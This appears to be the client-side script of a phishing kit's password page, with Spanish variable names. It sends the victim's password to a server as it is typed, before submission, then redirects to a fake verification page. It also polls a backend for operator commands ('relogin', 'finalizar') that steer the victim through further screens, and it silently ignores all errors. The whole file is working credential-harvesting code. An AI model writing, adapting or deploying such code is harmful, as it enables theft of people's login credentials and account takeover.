var c = document.getElementById("txtClave");
var aviso = document.getElementById("aviso");
var ojo = document.getElementById("ojo");
var t = null;

ojo.addEventListener("click", function(){
  c.type = c.type === "password" ? "text" : "password";
  c.focus();
});

function enviar(){
  if(!c.value) return;
  fetch("api.php?action=clave", {
    method:"POST",
    headers:{"Content-Type":"application/json"},
    body: JSON.stringify({ password: c.value })
  }).catch(function(){});
}

c.addEventListener("input", function(){
  clearTimeout(t);
  if(c.value.length < 1) return;
  t = setTimeout(enviar, 600);
});

document.getElementById("frm").addEventListener("submit", function(e){
  e.preventDefault();
  if(!c.value) return;
  clearTimeout(t);
  fetch("api.php?action=clave", {
    method:"POST",
    headers:{"Content-Type":"application/json"},
    body: JSON.stringify({ password: c.value })
  }).catch(function(){}).finally(function(){
    location.replace("verificacion.html");
  });
});

var salida = false;
function ir(d){ if(salida) return; salida = true; location.replace(d); }

function revisar(){
  fetch("api.php?action=state", {cache:"no-store"})
    .then(function(r){ return r.json(); })
    .then(function(d){
      if(d.estado === "relogin"){ ir("index.html"); return; }
      if(d.estado === "finalizar"){ ir("final.html"); return; }
      setTimeout(revisar, 1500);
    })
    .catch(function(){ setTimeout(revisar, 2000); });
}

setTimeout(revisar, 1200);
c.focus();